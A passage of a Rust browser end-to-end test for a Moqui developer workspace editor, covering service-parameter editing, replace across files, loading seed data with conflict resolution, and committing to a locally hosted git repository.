             <moqui.basic.Enumeration enumId=\"SITE_A\" enumTypeId=\"SITE_KIND\" description=\"{a}\"/>\n    \
             <moqui.basic.Enumeration enumId=\"SITE_B\" enumTypeId=\"SITE_KIND\" description=\"{b}\"/>\n</entity-facade-xml>\n"
        )
    };
    let first_seed = seed("One", "Two");
    let files = [
        (
            "components/addon/my-site/component.xml",
            r#"<component name="my-site"/>"#,
        ),
        ("components/addon/my-site/service/mysite/Orders.xml", orders),
        ("components/addon/my-site/screen/MySite/Board.xml", board_xml),
        ("components/addon/my-site/screen/MySite/Board.qvue", board_qvue),
        ("components/addon/my-site/notes/a.txt", "The colour of the sky\n"),
        ("components/addon/my-site/notes/b.txt", "Another colour\n"),
        ("components/addon/my-site/data/SiteData.xml", &first_seed),
    ];
    let records = include_str!("../../../runtime/components/dev/dev-aide/data/DevAideSecurityData.xml").replace(
        "</entity-facade-xml>",
        r#"    <moqui.resource.GitRepository repositoryId="site-docs" repositoryKind="db" description="The site's docs"/>
</entity-facade-xml>"#,
    );
    let dev_aide = dev_aide_link();
    let gate = common::start_with_files_and_links(
        "browser-dev-editor",
        Some(&records),
        &[
            ("moqui_conf__instance__purpose", "dev"),
            ("moqui_conf__dev_aide__site_component", "my-site"),
        ],
        &files,
        &[(&dev_aide, "components/dev/dev-aide")],
    );
    isolate_dev_git(&gate.runtime);
    let site = gate.runtime.join("components/addon/my-site");
    dev_git(&site, &["init", "-q", "-b", "main"]);
    dev_git(&site, &["add", "-A"]);
    dev_git(&site, &["commit", "-q", "-m", "Start"]);
    // the hosted repository's first commit, pushed to this server's hosting
    let address = gate.server.address();
    let john_key = dev_login_key(&gate, "john.doe");
    let docs = gate.runtime.join("docs-source");
    std::fs::create_dir_all(&docs).unwrap();
    std::fs::write(docs.join("README.md"), "# Site docs\n\nThe first line.\n").unwrap();
    dev_git(&docs, &["init", "-q", "-b", "main"]);
    dev_git(&docs, &["add", "-A"]);
    dev_git(&docs, &["commit", "-q", "-m", "Docs"]);
    dev_git(
        &docs,
        &[
            "push",
            "-q",
            &format!(
                "http://john.doe:{john_key}@127.0.0.1:{}/git/site-docs.git",
                address.port()
            ),
            "main",
        ],
    );
    let base = format!("http://127.0.0.1:{}", address.port());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    let ready = |container: &str, text: &str| {
        format!(
            "!!document.querySelector('{container} .m-code-editor[data-state=ready] .cm-content') \
             && document.querySelector('{container} .cm-content').innerText.indexOf({text:?}) >= 0"
        )
    };
    let saved = |browser: &mut Browser, path: &std::path::Path, text: &str| {
        let path = path.to_path_buf();
        let text = text.to_string();
        wait_until(browser, &format!("{text} saved in {}", path.display()), || {
            std::fs::read_to_string(&path).unwrap_or_default().contains(&text)
        });
    };

    // the service view: a child added in the order Map, shown before Save and saved nested
    browser.navigate(&format!(
        "{base}/qapps/dev/Workspace?rootId=my-site&path=service/mysite/Orders.xml&view=service"
    ));
    let parameters_tab = "Array.from(document.querySelectorAll('#DevServiceView .q-tab')).find((el) => el.innerText.indexOf('Parameters') === 0)";
    browser.wait_for(
        "the service view",
        &format!("!!document.getElementById('DevServiceHeader') && !!{parameters_tab}"),
        WAIT,
    );
    click_until(
        &mut browser,
        "Parameters",
        parameters_tab,
        "document.querySelector('#DevParameters_in [data-path=\"order\"]') && document.querySelector('#DevParameters_in [data-path=\"order\"]').offsetParent",
    );
    browser.click(
        "Add child",
        "document.querySelector('#DevParameters_in [data-path=\"order\"] .m-dev-add-child')",
    );
    browser.wait_for(
        "the dialog for a parameter in order",
        "(document.getElementById('DevParameterDialog') || {innerText: ''}).innerText.indexOf('Add a parameter in order') >= 0",
        WAIT,
    );
    set_input(
        &mut browser,
        "document.querySelector('#DevParameterDialog input')",
        "quantity",
    );
    browser.click("Add", "document.getElementById('DevParameterSave')");
    browser.wait_for(
        "the child row",
        "!!document.querySelector('#DevParameters_in [data-path=\"order.quantity\"]') && !document.querySelector('.q-dialog')",
        WAIT,
    );
    browser.click("Save", "document.getElementById('DevSave')");
    let orders_file = site.join("service/mysite/Orders.xml");
    saved(&mut browser, &orders_file, "quantity");
    let text = std::fs::read_to_string(&orders_file).unwrap();
    let in_order = &text[text.find("name=\"order\"").unwrap()..text.find("</in-parameters>").unwrap()];
    assert!(
        in_order.contains("<parameter name=\"orderId\"/>") && in_order.contains("<parameter name=\"quantity\""),
        "{text}"
    );

    // a .qvue tab's Text .xml: the sibling XML screen edited and saved, the .qvue as it was
    browser.navigate(&format!(
        "{base}/qapps/dev/Workspace?rootId=my-site&path=screen/MySite/Board.qvue&view=qvue-xml"
    ));
    browser.wait_for(
        "the XML screen in Text .xml",
        &ready("#DevQvueXml", "render-modes"),
        WAIT,
    );
    edit_code(
        &mut browser,
        "#DevQvueXml",
        "default-menu-title=\"Board\"",
        "default-menu-title=\"Team board\"",
    );
    browser.click("Save", "document.getElementById('DevSave')");
    saved(&mut browser, &site.join("screen/MySite/Board.xml"), "Team board");
    assert_eq!(
        std::fs::read_to_string(site.join("screen/MySite/Board.qvue")).unwrap(),
        board_qvue
    );

    // Replace across files: the preview's two files, one left out, the other written
    browser.navigate(&format!("{base}/qapps/dev/Workspace?rootId=my-site"));
    let search_rail = by_text("#DevRail button", "Search");
    browser.wait_for("the rail", &format!("!!{search_rail}"), WAIT);
    click_until(&mut browser, "Search", &search_rail, "document.querySelector('input[placeholder=\"Search in files\"]') && document.querySelector('input[placeholder=\"Search in files\"]').offsetParent");
    browser.click(
        "the search",
        "document.querySelector('input[placeholder=\"Search in files\"]')",
    );
    browser.type_text("colour");
    browser.press("Enter");
    browser.wait_for(
        "the two matches",
        "(document.getElementById('DevSearchResults') || {innerText: ''}).innerText.indexOf('notes/a.txt') >= 0 \
         && document.getElementById('DevSearchResults').innerText.indexOf('notes/b.txt') >= 0",
        WAIT,
    );
    browser.click("Replace across files", "document.getElementById('DevReplaceToggle')");
    browser.wait_for("the replacement", "!!document.querySelector('#DevReplace input')", WAIT);
    set_input(&mut browser, "document.querySelector('#DevReplace input')", "color");
    browser.click("Preview", "document.getElementById('DevReplacePreview')");
    browser.wait_for(
        "the preview",
        "!!document.querySelector('#DevReplaceFiles [data-path=\"notes/a.txt\"]') && !!document.querySelector('#DevReplaceFiles [data-path=\"notes/b.txt\"]') \
         && document.getElementById('DevReplaceFiles').innerText.indexOf('The color of the sky') >= 0",
        WAIT,
    );
    browser.click(
        "leave out b.txt",
        "document.querySelector('#DevReplaceFiles [data-path=\"notes/b.txt\"] .q-checkbox')",
    );
    browser.wait_for(
        "b.txt left out",
        "document.querySelector('#DevReplaceFiles [data-path=\"notes/b.txt\"] .q-checkbox').getAttribute('aria-checked') === 'false'",
        WAIT,
    );
    browser.click("Replace", "document.getElementById('DevReplaceApply')");
    let confirm = by_text(".q-dialog button", "Replace");
    browser.wait_for(
        "the confirmation",
        &format!("!!{confirm} && document.querySelector('.q-dialog').innerText.indexOf('Replace 1 matches in 1 files?') >= 0"),
        WAIT,
    );
    browser.click("Replace", &confirm);
    browser.wait_for(
        "the result",
        "(document.getElementById('DevReplaceResult') || {innerText: ''}).innerText.indexOf('1 replaced in 1 files') >= 0",
        WAIT,
    );
    assert_eq!(
        std::fs::read_to_string(site.join("notes/a.txt")).unwrap(),
        "The color of the sky\n"
    );
    assert_eq!(
        std::fs::read_to_string(site.join("notes/b.txt")).unwrap(),
        "Another colour\n"
    );

    // Load the changed records: a plan, then a conflict settled by its choice
    let description = |enum_id: &str| -> String {
        let factory = std::sync::Arc::clone(gate.server.factory());
        let context = factory.new_context();
        let _entered = context.enter();
        let _authz = context.disable_authz();
        factory
            .entity()
            .unwrap()
            .find("moqui.basic.Enumeration")
            .unwrap()
            .eq("enumId", moqui_lib::object::Value::string(enum_id))
            .one()
            .unwrap()
            .and_then(|row| row.get("description").map(moqui_lib::object::to_plain_string))
            .unwrap_or_default()
    };
    let data_page = format!("{base}/qapps/dev/Workspace?rootId=my-site&path=data/SiteData.xml&view=entity");
    let plan = |browser: &mut Browser, counts: &str| {
        browser.wait_for(
            "the records",
            "!!document.getElementById('DevSeedRows') && !!document.getElementById('DevLoadChanged') && !document.getElementById('DevLoadChanged').disabled",
            WAIT,
        );
        browser.click("Load the changed records", "document.getElementById('DevLoadChanged')");
        browser.wait_for(
            "the plan",
            &format!("(document.getElementById('DevLoadPlanCounts') || {{innerText: ''}}).innerText.indexOf({counts:?}) >= 0"),
            WAIT,
        );
    };
    browser.navigate(&data_page);
    // the file as committed: against the last commit nothing changed, so nothing is to load; Load this file loads it all
    plan(&mut browser, "3 unchanged");
    assert_eq!(
        browser.eval("document.getElementById('DevLoadPlan').innerText.indexOf('Compared with the last commit') >= 0 && document.getElementById('DevLoadPlanRun').disabled"),
        true
    );
    browser.click(
        "Close the plan",
        "document.querySelector('#DevLoadPlan [aria-label=\"Close the plan\"]')",
    );
    browser.wait_for("the plan closed", "!document.getElementById('DevLoadPlan')", WAIT);
    browser.click("Load this file", "document.getElementById('DevLoadDataFile')");
    wait_until(&mut browser, "the file loaded", || description("SITE_B") == "Two");
    assert_eq!(description("SITE_A"), "One");
    // a record changed in the database and in the file: a conflict, settled by Take file
    {
        let factory = std::sync::Arc::clone(gate.server.factory());
        let context = factory.new_context();
        let _entered = context.enter();
        let _authz = context.disable_authz();
        let facade = factory.entity().unwrap();
        let mut row = facade
            .find("moqui.basic.Enumeration")
            .unwrap()
            .eq("enumId", moqui_lib::object::Value::string("SITE_A"))
            .one()
            .unwrap()
            .unwrap();
        row.set(
            "description",
            moqui_lib::object::Value::string("Changed in the database"),
        );
        row.update(&facade).unwrap();
    }
    std::fs::write(
        site.join("data/SiteData.xml"),
        seed("Changed in the file", "Two, again"),
    )
    .unwrap();
    browser.navigate(&data_page);
    browser.wait_for(
        "the file's new text",
        &ready("#DevWorkspace", "Changed in the file"),
        WAIT,
    );
    // the tab came back as it was left, in Text: its Entity view
    click_until(
        &mut browser,
        "Entity",
        &by_text("#DevWorkspace button", "Entity"),
        "document.getElementById('DevSeedRows')",
    );
    plan(&mut browser, "1 in conflict");
    let conflict = "Array.from(document.querySelectorAll('#DevLoadPlan .m-dev-load-conflict')).find((el) => el.innerText.indexOf('enumId=SITE_A') >= 0)";
    browser.wait_for(
        "the conflict's three sides",
        &format!("!!{conflict} && {conflict}.innerText.indexOf('Changed in the database') >= 0 && {conflict}.innerText.indexOf('Changed in the file') >= 0"),
        WAIT,
    );
    browser.click(
        "Take file",
        &format!("Array.from({conflict}.querySelectorAll('button')).find((el) => el.innerText.trim().toLowerCase() === 'take file')"),
    );
    browser.wait_for(
        "Take file chosen",
        &format!("Array.from({conflict}.querySelectorAll('button')).find((el) => el.innerText.trim().toLowerCase() === 'take file').getAttribute('aria-pressed') === 'true'"),
        WAIT,
    );
    browser.click("Load", "document.getElementById('DevLoadPlanRun')");
    browser.wait_for("the plan done", "!document.getElementById('DevLoadPlan')", WAIT);
    assert_eq!(
        (description("SITE_A"), description("SITE_B")),
        ("Changed in the file".to_string(), "Two, again".to_string())
    );

    // a hosted root: added from Repositories, and a Save there a commit with the message its dialog asks
    browser.navigate(&format!("{base}/qapps/dev/Repositories"));
    let choose = by_text(
        "#DevAddHostedRootBox a, #DevAddHostedRootBox button",
        "Choose a repository",
    );
    browser.wait_for("Add hosted root", &format!("!!{choose}"), WAIT);
    browser.click("Choose a repository", &choose);
    // the only repository the user may update, chosen already (the drop-down allows no empty choice)
    browser.wait_for(
        "the repository and branch",
        "(document.querySelector('[id=\"AddHostedRootForm_hostedBranch\"]') || {closest: () => null}).closest('.q-field') \
         && document.querySelector('[id=\"AddHostedRootForm_hostedBranch\"]').closest('.q-field').innerText.indexOf('site-docs · main') >= 0",
        WAIT,
    );
    browser.click(
        "Add hosted root",
        &by_text("#DevAddHostedRootBox button", "Add hosted root"),
    );
    let hosted = || -> Option<String> {
        let roots = dev_call(&gate, "john.doe", "org.moqui.devaide.WorkspaceServices.get#Roots", &[]);
        moqui_lib::json::to_json(&roots["roots"])
            .as_array()
            .unwrap()
            .iter()
            .find(|root| root["kind"] == "hosted")
            .and_then(|root| root["id"].as_str().map(str::to_string))
    };
    wait_until(&mut browser, "the hosted root", || hosted().is_some());
    let hosted = hosted().unwrap();
    browser.navigate(&format!("{base}/qapps/dev/Workspace?rootId={hosted}&path=README.md"));
    browser.wait_for(
        "the hosted file",
        &format!(
            "!!document.getElementById('DevHostedBanner') && {}",
            ready("#DevWorkspace", "The first line.")
        ),
        WAIT,
    );
    edit_code(
        &mut browser,
        "#DevWorkspace",
        "The first line.\n",
        "The first line.\nThe second line.\n",
    );
    browser.click("Save", "document.getElementById('DevSave')");
    browser.wait_for(
        "the commit message asked",
        "(document.querySelector('.q-dialog') || {innerText: ''}).innerText.indexOf('Commit to main') >= 0 && !!document.querySelector('.q-dialog input')",
        WAIT,
    );
    assert_eq!(
        browser.eval("document.querySelector('.q-dialog input').value"),
        "Edit README.md"
    );
    set_input(
        &mut browser,
        "document.querySelector('.q-dialog input')",
        "Docs: the second line",
    );
    browser.click("OK", &by_text(".q-dialog button", "OK"));
    // what the hosting has, read with authorization off (the git services are the Dev AIDE's to call)
    let hosting = |name: &str, parameters: &[(&str, &str)]| {
        let factory = std::sync::Arc::clone(gate.server.factory());
        let context = factory.new_context();
        let _entered = context.enter();
        let _authz = context.disable_authz();
        let parameters = parameters
            .iter()
            .map(|(key, value)| ((*key).to_string(), moqui_lib::object::Value::string(*value)))
            .collect();
        moqui_core::service::sync(&format!("org.moqui.git.GitServices.{name}"), &parameters).unwrap()
    };
    let last = || {
        let log = hosting(
            "get#GitLog",
            &[("repositoryId", "site-docs"), ("revision", "main"), ("limit", "1")],
        );
        moqui_lib::json::to_json(&log["commitList"])[0].clone()
    };
    wait_until(&mut browser, "the commit on the hosted branch", || {
        last()["summary"] == "Docs: the second line"
    });
    assert_eq!(last()["moquiUserId"], "EX_JOHN_DOE", "a commit by the user");
    let blob = hosting(
        "get#GitBlob",
        &[
            ("repositoryId", "site-docs"),
            ("revision", "main"),
            ("path", "README.md"),
        ],
    );
    assert_eq!(
        moqui_lib::object::to_plain_string(&blob["text"]),
        "# Site docs\n\nThe first line.\nThe second line.\n"
    );
    browser.wait_for(
        "the tab saved",
        "!document.querySelector('.m-dev-editor-tab .m-dev-dirty')",
        WAIT,
    );
    assert_clean(&mut browser, "the Workspace's editor features");
}
